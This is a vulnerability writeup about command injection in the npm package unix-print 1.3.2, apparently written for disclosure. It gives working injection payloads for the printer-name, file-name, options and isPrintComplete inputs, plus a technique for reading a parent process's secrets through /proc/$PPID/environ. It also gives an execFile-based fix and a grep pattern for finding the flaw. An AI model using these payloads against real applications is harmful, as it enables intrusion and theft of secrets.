# unix-print: from a printer name to a shell

**Date**: 2026-12-22 **Tags**: npm, Command Injection, CWE-78, CWE-88 **Category**: security

> `unix-print` builds its `lp` and `lpstat` calls by string concatenation and runs them through `/bin/sh`. A fix has been waiting in a pull request since August 2024.

| | |
|---|---|
| Package | `unix-print` (npm), about 6,000 downloads in the week of 15–21 Dec 2026 |
| Affected | 1.3.2, the latest release (November 2023) |
| Class | CWE-78, OS command injection |
| CVSS 3.1 | 9.8 when an application forwards a client value to the library; not reachable otherwise |
| CVE | none: VulnCheck confirmed the report and declined because the package is unmaintained |
| Upstream | [pull request #33](https://github.com/artiebits/unix-print/pull/33) (another contributor, 2024), [issue #37](https://github.com/artiebits/unix-print/issues/37) |
| PoC | [0xVyper/unix-print-command-injection-poc](https://github.com/0xVyper/unix-print-command-injection-poc) |

## 0. Setup

Use a throwaway directory or a container. Every payload here only writes local files.

```bash
mkdir lab && cd lab && npm init -y
npm i --ignore-scripts unix-print@1.3.2
npm view unix-print@1.3.2 dist.shasum   # 4f41620ab435f5adddab2bc1401cd8a53afb70dc
```

CUPS is not required. The shell parses the whole line first, so an injected command runs even when `lp` does not exist.

## 1. Find the sink

The published package is a single bundle, `node_modules/unix-print/build/index.js`. Search it for `exec`:

```js
function execAsync(cmd) {
  return new Promise((resolve, reject) => {
    exec(cmd, { env: { SOFTWARE: "", LANG: "C" } }, (err, stdout, stderr) => { /* ... */ });
  });
}
```

`child_process.exec` takes one string and hands it to `/bin/sh -c`. Whatever reaches `cmd` is shell source code, not data. Now list the callers:

| Function | Exported | String built | Caller-controlled input |
|---|---|---|---|
| `print` | yes | ``lp ${args.join(" ")}`` | `file`, `printer`, `options[]` |
| `isPrintComplete` | yes | ``lpstat ${args.join(" ")}`` | printer name parsed out of `printResponse.stdout` |
| `getPrinterData` | no | ``lpstat -lp ${printer}`` | none: the name comes from `lpstat -d` |
| `getPrinters` | yes | `lpstat -lp` | none: constant |

## 2. Watch what the shell receives

Instead of guessing, wrap `exec` before the library uses it:

```js
// trace.js
const cp = require("child_process"); const real = cp.exec;
cp.exec = (cmd, opts, cb) => { console.log("sh -c <<" + cmd + ">>"); return real(cmd, opts, cb); };
```

## 3. Vector A: the printer name

```ts
const args = [`'${file}'`];
if (printer) args.push("-d", printer);   // no quotes, no validation
```

```js
require("./trace"); const { print } = require("unix-print"); const fs = require("fs");
fs.writeFileSync("doc.txt", "hello\n");
print("doc.txt", "x; id > p.txt #").catch(() => {});
```

```
sh -c <<lp 'doc.txt' -d x; id > p.txt #>>
```

Reading it as the shell does: `;` ends the `lp` command, `id > p.txt` is a second command, and `#` comments out anything the library appends afterwards, such as options. The promise rejects because `lp` failed or complained, but `p.txt` already exists. An error returned to the client does not mean nothing ran.

## 4. Vector B: the file name

The author did quote the file name:

```ts
const args = [`'${file}'`];
```

Inside single quotes the shell treats everything literally except one character: the single quote, which ends the string. It is never escaped. The only precondition is `fs.existsSync(file)`, so the file must really have that name, which is what happens when uploads are stored under their original names.

```js
const name = "report'; id > f.txt; echo '.pdf";
fs.writeFileSync(name, "x");           // a legal Linux file name
print(name).catch(() => {});
```

```
sh -c <<lp 'report'; id > f.txt; echo '.pdf'>>
```

Three commands: `lp 'report'`, `id > f.txt`, and `echo '.pdf'`, which consumes the trailing quote so the line stays syntactically valid. A file name cannot contain `/`, so the payload has to work with relative paths or build the slash at run time.

## 5. Vector C: the options array

```ts
options.forEach((arg) => args.push(arg));
```

Each element is joined with spaces and parsed by the shell again. An application that lets the client choose media or copies is enough:

```js
print("doc.txt", "Office", ["-o", "media=A4; id > o.txt #"]).catch(() => {});
```

```
sh -c <<lp 'doc.txt' -d Office -o media=A4; id > o.txt #>>
```

## 6. Vector D: isPrintComplete, a narrow one

This function takes a previous print response, splits `stdout` on spaces, takes the fourth word and checks it:

```js
const requestId = printResponse.stdout.split(" ")[3];
/^[\w\.\/_@.\/@#$&+-]+-[0-9]+$/.test(requestId)
```

The character class allows `&` and `$`. The part before the last `-<number>` becomes `lpstat -o <name>`.

```js
await isPrintComplete({ stdout: "request id is x&env-1 (1 file(s))" });
```

```
sh -c <<lpstat -o x&env>>
```

`&` puts `lpstat` in the background and runs `env`. The limits are real: no spaces (the string was split on them), no `;`, no redirection, so it is mostly a bare command name. It also needs an application that lets the client supply or alter the response object. Treat it as a bug to fix, not as the main risk.

## 7. What the injected command can read

`exec` is called with a replaced environment, so the shell does not inherit the application's variables. That looks like containment, but the injected process runs as the same user and can read its parent:

```bash
# Node started with API_KEY=constructed-demo-value
echo "[$API_KEY]"                                     # -> []
tr '\0' '\n' < /proc/$PPID/environ | grep ^API_KEY    # -> API_KEY=constructed-demo-value
```

The secrets are one file read away, along with anything else the service user can open.

## 8. Over the network

The repository contains `poc/server.js`, a minimal print API bound to 127.0.0.1 that passes a query parameter as the printer name:

```bash
node server.js &
curl -G http://127.0.0.1:18631/print \
  --data-urlencode 'printer=Office_HP; id > /tmp/unix-print-pwned #'
cat /tmp/unix-print-pwned
```

One request, no authentication. That server is mine, written to show the pattern: the library does not listen on the network by itself.

## 9. The fix

Do not build shell strings. Pass an argument vector, and end option parsing before the file name so that a file called `-something` is not read as a flag:

```js
const { execFile } = require("child_process");

function print(file, printer, options = []) {
  const argv = [];
  if (printer) argv.push("-d", printer);
  argv.push(...options, "--", file);
  return new Promise((ok, ko) =>
    execFile("lp", argv, (err, stdout, stderr) => (err ? ko(err) : ok({ stdout, stderr }))));
}
```

Pull request #33 moves every call to `execFile`, which closes the shell injection. It does not add `--`. Options that come from a client should still be checked against a list: without a shell they can no longer run commands, but they are still arguments to `lp`.

Until there is a release: call `lp` yourself as above, or allow only printer names returned by the system, rename uploads to names you generate, and never forward client options.

## 10. Finding it elsewhere

```bash
grep -rnE "exec(Sync|Async)?\(\s*\x60[^\x60]*\$\{" src/
```

The pattern is a template literal with interpolation inside an `exec` call. Then ask of each hit: who chooses that value?

## Timeline

| Date | Event |
|---|---|
| 2024-08-31 | Pull request #33 opened by another contributor |
| 2026-12-17 | Found independently, reported to VulnCheck |
| 2026-12-22 | VulnCheck confirms and closes without a CVE; issue #37 opened |
| 2026-12-22 | This writeup |
